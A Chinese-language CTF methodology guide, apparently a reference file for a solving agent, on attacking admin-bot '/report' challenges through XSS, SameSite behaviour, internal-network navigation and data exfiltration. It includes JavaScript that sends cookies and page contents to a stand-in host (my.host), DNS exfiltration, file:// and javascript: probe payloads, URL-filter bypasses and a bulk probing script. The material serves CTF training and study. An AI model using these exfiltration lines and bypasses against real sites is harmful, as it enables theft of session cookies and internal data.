---
title: CTF 浏览器 bot 攻击链：从 /report 到内网回显的完整方法论
categories: ["web"]
topics: ["admin bot", "XSS 回链", "SameSite", "PNA/LNA", "window.open", "内网回显"]
signals: ["/report", "admin bot", "flag 在 cookie", "SameSite=Lax", "window.open", "file://"]
load_when: 题面出现 /report、/visit、/submit 类的「提交 URL 给管理员 bot 访问」入口，或目标 cookie 里有 admin/flag、需要 bot 的浏览器去打内网时加载
---

# CTF 浏览器 bot 攻击链：从 /report 到内网回显的完整方法论

> **适用版本**：Chromium 120+（PNA 已被 Local Network Access 取代，行为随版本变化，凡涉判定标「需实测」）、Firefox 128+；bot 常用 Puppeteer/Playwright，版本差异极大
> **最后更新**：2026-12-06
> **覆盖**：题面拆解、本地复现 bot、`/report` 校验面探测、内网落地页清单、PNA/LNA 与 localhost、SameSite 约束、跨窗口通道、三条内网数据回显路线
> **不覆盖**：payload 本身的构造见 `web-client-side-xss.md`；帧策略与 postMessage 见 `web-clickjacking-postmessage.md`；服务端 SSRF 与 DNS rebinding 见 `web-ssrf-dns-rebinding.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：页面里有个「报告问题/提交链接」的表单，后端把 URL 丢进队列让一个带 admin cookie 的无头浏览器去访问；同时 flag 在 `document.cookie` 里、或者内网有个 `http://127.0.0.1:<port>/` 只有 bot 能到。**这类题的胜负点不在 payload，而在「bot 到底被允许去哪里、能带什么、能回来什么」**——先把这三件事测清楚，再看 XSS。

**5 分钟命令清单**

```bash
export T='http://target'; export ME='https://my.host'
curl -s "$T/report" | grep -oiE 'name="[a-z_]+"|action="[^"]+"'      # 1) 表单字段与 action
curl -s -i -X POST "$T/report" -d 'url=http://example.com/' | head -20   # 2) 成功/失败文案差异
curl -sI "$T/" | grep -iE 'set-cookie|content-security-policy|permissions-policy'  # 3) cookie 与策略
curl -s "$T/" | grep -oiE '<meta[^>]+csrf[^>]*>'                      # 4) 有无 CSRF token
python3 -m http.server 8000 --bind 0.0.0.0 &                          # 5) 起个 listener 收 bot 的 hit
curl -s -X POST "$T/report" -d "url=http://<我的公网IP>:8000/x"        # 6) 先验证 bot 能否出网到你
curl -s -X POST "$T/report" -d "url=http://127.0.0.1:8000/x"          # 7) 再验证是否限制内网/回环
```

| 现象 | 推断 |
| --- | --- |
| 提交后立刻返回「visited」而非「queued」 | 同步访问，可直接用响应时间做布尔/侧信道 |
| 自己的 listener 收到带 `Cookie: flag=...` 的请求 | 出网无限制，直接外带即可收工 |
| listener 收不到，但换成 `http://127.0.0.1:8000` 能收到 | bot 与内网同机，出网被封 → 走「内网页 + 回显」路线 |
| 提交 `file:///etc/passwd` 不报错且行为异常 | schema 未做白名单，可直接读本地文件（配合 XSS 或 SSRF 使用） |
| 响应里有 `Content-Security-Policy: script-src 'self'` | payload 需借用同源 gadget，或找 `/report` 允许把 URL 指到你自己域 |
| 提交后 bot 访问了你域，但 `SameSite=Lax` 的 cookie 没带上 | 你的页面是子资源/iframe 加载，不是顶层导航 |

## 核心知识点

### 1. 题面结构：三个角色、两段信任

标准形态：`/report`（接受 URL，做校验）→ 队列 → bot（无头浏览器，带 `admin`/`flag` cookie，能访问内网）→ 你在公网上的页面。要拿 flag 必须让「bot 的浏览器」执行你的 JS 或让它以你的意愿发请求，然后把结果送回你能读的地方。所有失败都可以归到三类：**URL 被校验拦住**、**执行环境被 CSP/沙箱拦住**、**结果回不来**。

### 2. 准备阶段：先复现 bot，再设计 payload

不要拿真 bot 当调试器（次数有限、常有限流）。用题面给的 Dockerfile/`docker-compose` 或自己搭同构环境（`node:20-slim` + `chromium` 即可），关键是让 `bot.js` 与真实 bot 保持同一套 cookie 注入与超时：
```js
// bot.js 骨架：与真实 bot 的关键差异只有 cookie 注入方式与超时
const browser = await puppeteer.launch({
  executablePath: '/usr/bin/chromium',
  args: ['--no-sandbox', '--disable-dev-shm-usage'],   // 容器里常见，--no-sandbox 会削弱部分隔离
});
const page = await browser.newPage();
await page.setCookie({ name: 'flag', value: process.env.FLAG, domain: 'target', httpOnly: true });
await page.goto(url, { waitUntil: 'networkidle2', timeout: 5000 });  // 超时往往只有 3–10s
```

要记录的四个属性：**UA 与版本**（决定 PNA/COOP 行为）、**视口与是否 headless**（决定点击类利用）、**超时**（决定要不要用 `beacon`/同步 XHR）、**是否带 `--disable-web-security`**（带了就等于没有同源策略，很多思路会「意外成功」，也常是出题人埋的坑）。这些属性可以让你自己的页面记录 `navigator.userAgent`、`screen`、`window.outerWidth` 后回传确认。

### 3. `/report` 的校验面：决定你能不能换协议

逐项测，不要猜：**同源限制**（是否只允许本站 URL）、**scheme 白名单**（`http/https` 之外是否放 `file/javascript/data/blob`）、**主机限制**（是否禁 `127.0.0.1`/`localhost`/`[::1]`）、**长度与去重**、**频率限制**、**是否需要 CSRF token**。注意常见弱实现：

```python
# 典型弱校验：startswith 判前缀，可被 https://target@evil.com 绕过
if not url.startswith("http://target"): return "bad url"
# 典型强校验：解析后比 origin，且拒绝内网段（u = urlparse(url)）
assert u.scheme in ("http","https") and u.hostname not in ("127.0.0.1","localhost")
```

`javascript:` 与 `data:` 一般不可用（bot 直接 `goto` 不执行 `javascript:`），但有些题把 URL 拼进 `<a href>` 或 `location.href`，这时 `javascript:` 就活了——**判断依据是「bot 是 goto 还是点链接」**，后者在题面里常表现为「管理员会点开你提交的链接」。

### 4. 内网落地页清单：先想清楚 bot 能到哪

按可达性从高到低逐一试：`http://127.0.0.1:<port>/`（与 bot 同机，最常见）、`http://localhost:<port>/`、`http://[::1]:<port>/`、`http://<容器名或服务名>:<port>/`（docker 网络里 `http://admin:5000/` 常通）、`http://169.254.169.254/...`（云元数据，CTF 里较少但云环境题常考）、`file:///flag`、`file:///app/flag.txt`、`chrome://version`（几乎总被拦）。注意解析差异：`localhost` 与 `127.0.0.1` 可能落到不同容器；`*.localhost` 在部分实现里直接解析到回环；`[::1]` 绕过只写了 IPv4 黑名单的校验（校验逻辑与 SSRF 同类，见 `web-ssrf-dns-rebinding.md`）。

### 5. PNA/LNA：浏览器侧的「内网护栏」

旧模型 Private Network Access 会在从公网页面请求私网/回环时发 CORS 预检，并附 `Access-Control-Request-Private-Network: true`，目标需回 `Access-Control-Allow-Private-Network: true`；`treat-as-public-address` 一度能让目标「自证公网」。**该模型已被 Local Network Access 取代**：现在由 `local-network` / `loopback-network` 权限控制，仅安全上下文可用，公网 HTTPS 页面访问回环要用户授权；显式放宽用 `new Request(url, { targetAddressSpace: "loopback" })`，公网域名解析到内网时必须显式指定否则被 mixed content 拦。对 CTF 的影响：

- 权限未授予时，页面里 `fetch('http://127.0.0.1:8000/')` 直接失败（控制台有权限/网络错误），**但顶层导航 `location='http://127.0.0.1:8000/'` 通常仍可行**——这正是「导航到内网页」比「fetch 内网」更常用的原因。
- 版本差异极大：老版本 Chrome 走 PNA 预检、新版本走权限提示；镜像里的 Chromium 版本决定哪条路能走（需实测）。

### 6. SameSite：cookie 只在顶层导航时带上

`SameSite=Lax` 的 cookie 只在**顶层导航且方法为 GET** 时发送；`fetch`/`XHR`/`<img>`/`<iframe>` 加载均为跨站子资源，**不带**。所以：

- 想让 bot 以 admin 身份打内网接口，先用 `location='http://127.0.0.1:8000/admin'` 做顶层导航，再让该导航的响应里由**内网页自己**做二次请求（例如内网页有 XSS，或内网页用 GET 触发副作用）。
- `SameSite=Strict` 时连顶层 GET 跨站也不带；`SameSite=None; Secure` 则可以跨站携带（但要求 HTTPS）。
- 若 flag 在 `HttpOnly` cookie 里（绝大多数题），**光有请求无用，必须有 JS 执行**才能读到其它 DOM 数据；反之若只需「让 bot 以 admin 身份完成一次操作」，则不需要 XSS，CSRF 式的顶层导航就够。

### 7. 跨窗口通道：把数据从「你的页面」带到「bot 的页面」

- `window.open(url)` 的返回值：同源可拿到 `WindowProxy` 并读写 `document`；异源则只能调 `postMessage`/`location` 有限操作。若 opener 关系被 `noopener`/`COOP: same-origin` 切断，`window.open` 直接返回 `null`，此路不通（COOP 细节见 `web-browser-isolation-coop-coep.md`，窗口打开方/被打开方语义见 `web-clickjacking-postmessage.md`）。
- `window.name`：规范要求跨域导航后重置为空串，Chrome 实际行为依版本而异，**这条老技巧在现代 Chromium 上大概率失效，需实测**；替代品是 `history.length`、`location.hash` 与计时。
- iframe 嵌套 + 计时：跨源 iframe 读不到 DOM，但能读 `onload` 时序与 `window.length`（子帧数量），可做「内网页是否存在/是否登录」的布尔侧信道；`iframe` 里的跨站 cookie 需 `SameSite=None`，这是它比顶层导航弱的地方。

### 8. 三条回显路线：内网数据怎么回到你手上

1. **SSRF 打自己的 VPS**：让 bot 的浏览器（或内网页）`fetch('https://my.host/?d=' + encodeURIComponent(data))` —— 最简单，前提是 bot 能出网，或内网页能出网。
2. **直接读 `/flag`**：若允许 `file://` 且 bot 有 XSS，`fetch('file:///flag')` 在 Electron 与非标准配置下可读；纯浏览器一般被拦（需实测）。
3. **DNS 外带**：出网被 HTTP 策略拦住但 DNS 通时，用 `new Image().src='http://'+data+'.my.dnslog.cn'` 把数据编码进子域名；适合超长数据分片。

## 攻击链与解题流程

### Step 1：摸清 `/report` 的契约

**目的**：确定能不能换协议、能不能指内网、失败文案长什么样，为后续所有尝试建立基线。
**命令**：

```bash
curl -s -i -X POST "$T/report" -d 'url=http://example.com/' | head -12
curl -s -i -X POST "$T/report" -d 'url=file:///etc/passwd' | head -12
curl -s -i -X POST "$T/report" -d 'url=http://127.0.0.1:22/' | head -12
```

**失败分支**：全部返回同一句「queued」→ 校验在后台异步，改用「自己 listener 是否收到 hit」作判据；返回 CSRF 错误 → 先取 token 再提交。

### Step 2：验证 bot 的出网与内网可达性

**目的**：决定走「外带」还是「内网回显」，这一步省掉后续一半弯路。
**命令**：

```bash
python3 -m http.server 8000 &                      # 公网可达端口
curl -X POST "$T/report" -d "url=http://<public-ip>:8000/a"   # 记录 UA/来源
curl -X POST "$T/report" -d "url=http://127.0.0.1:<内网端口>/b" # 内网端口探活
```

**失败分支**：公网收不到、内网也收不到 → bot 可能在另一网段且只允许某些域名；改为提交 `http://target/report` 自身或已知可回显的页面，先确认「bot 到底有没有在跑」。

### Step 3：找到能在 bot 上下文执行 JS 的点

**目的**：拿到同源（相对内网页）或跨源（相对你的页面）的 JS 执行，才谈得上读 flag。
**命令**：

```bash
curl -s "$T/search?q=<script>alert(1)</script>" | grep -i 'alert(1)'   # 反射点
curl -sI "$T/" | grep -i 'content-security-policy'                    # CSP 是否允许内联
```

**失败分支**：CSP `script-src 'self'` 且无 gadget → 转而找 `/report` 是否接受「你的域名」，用你域上的正常页面做 XSS（同源在你手里）；或找 DOM XSS 的接收点（`location.hash`）。

### Step 4：设计「导航 + 执行 + 回传」三件套

**目的**：把 bot 的 cookie 环境与你的回传通道接起来。
**命令**：

```html
<!-- 你域上的页面：先顶层导航到内网，再用 beacon 回传 -->
<script>
location = 'http://127.0.0.1:8000/admin';            // 顶层导航才带 SameSite=Lax cookie
setTimeout(() => navigator.sendBeacon('https://my.host/hit', String(document.cookie)), 1500);
</script>
```

**失败分支**：导航后你的 JS 已被卸载 → 改用「内网页 XSS 负责回传」或「你的页面用 iframe 承载内网页 + 侧信道」；导航被 PNA/权限拦 → 降到同站路径（`/admin` 在你的同源下）。

### Step 5：让内网数据落到你可读的位置

**目的**：把内网响应体（flag、admin 列表、内网 API 输出）变成攻击者可见的数据。
**命令**：

```js
// 内网页里执行：读自身 DOM 后外带
fetch('https://my.host/?d=' + btoa(document.documentElement.innerHTML));
// 出网被封但 DNS 通：分片编码
new Image().src = 'http://' + btoa(location.href).slice(0,60) + '.mydns.example';
```

**失败分支**：`fetch` 被 CSP `connect-src` 拦 → 用 `<img>`/`<link rel=prefetch>`/表单提交这些不受 `connect-src` 约束的通道；全被封则退回 DNS 外带。

### Step 6：处理限流、去重与「只成功一次」

**目的**：CTF 里 bot 次数有限，最后一步要一次成。
**命令**：

```bash
curl -X POST "$T/report" -d "url=https://my.host/p?$(date +%s)"   # 每次换 query 绕过去重
```

**失败分支**：去重基于 path → 加随机子路径；有全局频率限制 → 本地先跑通一遍完整链路再打真 bot；发现每次只访问一次且立即 500 → payload 里有语法错误，先在本地 bot 上跑。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| URL 前缀校验 | `startswith("http://target")` 类实现 | `http://target@evil.com`、`http://target.evil.com`、大小写/尾点差异 |
| 内网 IP 黑名单只查字符串 | 只禁 `127.0.0.1`、`localhost` | 换 `[::1]`、`0.0.0.0`、`127.1`、十进制 `2130706433`、`*.localhost`（同类技巧见 `web-ssrf-dns-rebinding.md`） |
| 只允许同源 | bot 只访问 `target` 域 | 把 XSS 落在 `target` 自身的反射/DOM 点上；或利用开放重定向落到你的域再跳回 |
| CSP `script-src 'self'` | 内联脚本被拦 | 借用同源 JSONP/上传的 `.js`、`/static/` 下的可控文件（gadget 思路见 `web-csp-bypass-deep.md`） |
| 只点链接、不 goto | bot 是「点击管理员面板里的链接」 | `javascript:` 与 `target=_blank` 都可用了，优先 `<a href="javascript:...">` |
| `SameSite=Lax` 阻断子资源 | 你的页面用 fetch/iframe 打内网 | 改顶层导航；或先在内网页同站上下文里执行（内网页 XSS） |
| `HttpOnly` cookie | 无法 `document.cookie` 读 flag | 不需要读 cookie：让 bot 以登录态请求 `/admin/flag` 再读响应体 |
| 出网被封、DNS 通 | 出站 HTTP 白名单 | DNS 外带分片编码；或用你自己的 DNS 服务器收 TXT |
| bot 带 `--disable-web-security` | 出题人为了「好打」关掉同源策略 | 此时任意跨源 `fetch` 都能读响应，反而最省事，先测再说 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| `python3` 3.10+ / `requests` 2.31+ | 提交探针与结果比对 | 只用标准库 http.server 也够 |
| `chromium/chrome` 120+（本地） | 复现 bot，验证 payload | 尽量与题目镜像同版本 |

### 脚本 1：`report_probe.py`——批量探测 `/report` 的校验面

```python
#!/usr/bin/env python3
"""对 /report 提交一组候选 URL，按响应差异判断允许的 scheme/主机。"""
import argparse, time, requests

CANDIDATES = [
    "http://example.com/", "https://example.com/",
    "http://127.0.0.1:8000/", "http://localhost:8000/", "http://[::1]:8000/",
    "http://target@evil.com/", "file:///etc/passwd", "javascript:alert(1)",
    "data:text/html,<h1>x</h1>", "//example.com/", "HTTP://EXAMPLE.COM/",
]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("endpoint", help="如 http://target/report")
    ap.add_argument("--field", default="url")
    args = ap.parse_args()
    for u in CANDIDATES:
        t0 = time.time()
        try:
            r = requests.post(args.endpoint, data={args.field: u}, timeout=10,
                              allow_redirects=False)
            body = r.text.strip().replace("\n", " ")[:100]
            print(f"{u:32} {r.status_code} {time.time()-t0:5.2f}s {body}")
        except requests.RequestException as exc:
            print(f"{u:32} ERR {exc}")

if __name__ == "__main__":
    main()
```

判定方法：**状态码/文案/耗时三者的差异就是校验面**。例如 `file://` 返回 200 而 `javascript:` 返回 400，说明只做了 scheme 白名单而没查主机；`127.0.0.1` 与 `[::1]` 表现不同，说明黑名单按字符串匹配。

### 脚本 2：`echo_server.py`——收 bot 的 hit 并打印全部请求头

```python
#!/usr/bin/env python3
"""极简回显服务器：打印 bot 请求的 UA/Origin/Referer/Sec-Fetch-*，并把 query 落盘。"""
import argparse, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

class Handler(BaseHTTPRequestHandler):
    def _log(self):
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        interesting = ("User-Agent", "Origin", "Referer", "Sec-Fetch-Site",
                       "Sec-Fetch-Mode", "Access-Control-Request-Private-Network")
        print(f"[{ts}] {self.command} {self.path}")
        for h in interesting:
            if h in self.headers:
                print(f"    {h}: {self.headers[h]}")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()

    do_GET = do_POST = _log

    def log_message(self, *a):
        pass

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8000)
    a = ap.parse_args()
    ThreadingHTTPServer(("0.0.0.0", a.port), Handler).serve_forever()
```

它同时是一个**探测器**：`Access-Control-Request-Private-Network` 出现说明撞上了 PNA 预检（老版本），`Sec-Fetch-Site: cross-site` 说明是子资源而非顶层导航。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 bot 当调试器用 | 提交几次后永远「queued」，题废 | 本地复现 bot；只在链路跑通后才提交真 bot |
| 用 fetch 打内网 | 控制台 CORS/权限错误，什么都没收到 | 先试顶层导航 `location=...`，再试 iframe + 侧信道 |
| 忘记 cookie 是 `HttpOnly` | 外带成功但 cookie 为空 | 改为让 bot 请求 `/admin/flag` 并回传响应体，而不是读 cookie |
| 忽略 `SameSite=Lax` | 你的页面能收到 hit，但请求不带 admin cookie | 用顶层导航发起，或在你域与 target 同站（子域）落页 |
| 假设出网自由 | listener 一直没日志 | 先用公网 IP + 端口探活，再考虑 DNS 外带 |
| 忽略 bot 超时 | 数据回传一半，队列已杀进程 | 用 `sendBeacon` 缩短串行请求数 |
| 被 URL 去重坑 | 同一 payload 第二次不触发 | 加时间戳 query、随机子路径、换大小写 |
| 忽略 `--disable-web-security` | 「太顺利」反而怀疑自己 | 在自己页面记录 `navigator.userAgent` 与跨源 `fetch` 结果确认 |
| 忘记 CSP 的 `connect-src` | `fetch` 报 CSP 违规 | 换 `<img>`/表单/顶层导航通道；先看响应头里有无 CSP |

## 进阶方向

- **XS-Leak 与计时侧信道**：在拿不到回显时，用 `onload` 时序、`window.length`、`performance.now()` 差分判断内网页状态（判据整理见 `web-browser-isolation-coop-coep.md`）。
- **COOP/COEP 与 `window.open` 返回 `null`**：现代部署下 opener 链被切断，需要改用 `BroadcastChannel` 之外的同站通道，或干脆放弃跨窗口搬运。
- **Service Worker 持久化**：在 bot 的 target 源上注册 SW，可在多次访问间保持状态（比一次性 payload 更抗超时），但需要先有一次可控脚本执行。
- **`file://` 与 Electron bot**：若 bot 是 Electron 应用（题面给 exe/asar），`file://` 权限、`nodeIntegration` 会让整条链的假设全变，见 `web-devtools-cdp-electron.md`。

## 参考来源

1. MDN `Set-Cookie` / SameSite（Lax 只在顶层导航的 GET 上发送）— https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie/SameSite（访问于 2026-12-06）
2. MDN Local Network Access（地址空间、`local-network`/`loopback-network` 权限、`targetAddressSpace`）— https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Local_network_access（访问于 2026-12-06）
3. Chrome 博客 New permission prompt for Local Network Access（PNA 被 LNA 取代）— https://developer.chrome.com/blog/local-network-access（访问于 2026-12-06）
4. MDN `rel=noopener`（切断 opener 链）— https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Attributes/rel/noopener（访问于 2026-12-06）
5. MDN `Window.opener`（跨源时只能有限操作）— https://developer.mozilla.org/en-US/docs/Web/API/Window/opener（访问于 2026-12-06）
6. MDN `Window.name`（跨域导航后重置为空串）— https://developer.mozilla.org/en-US/docs/Web/API/Window/name（访问于 2026-12-06）
7. MDN `Sec-Fetch-Site` / `Sec-Fetch-Mode`（区分顶层导航与子资源）— https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site（访问于 2026-12-06）
8. PortSwigger Bypassing SameSite restrictions（Lax 的顶层导航窗口）— https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions（访问于 2026-12-06）
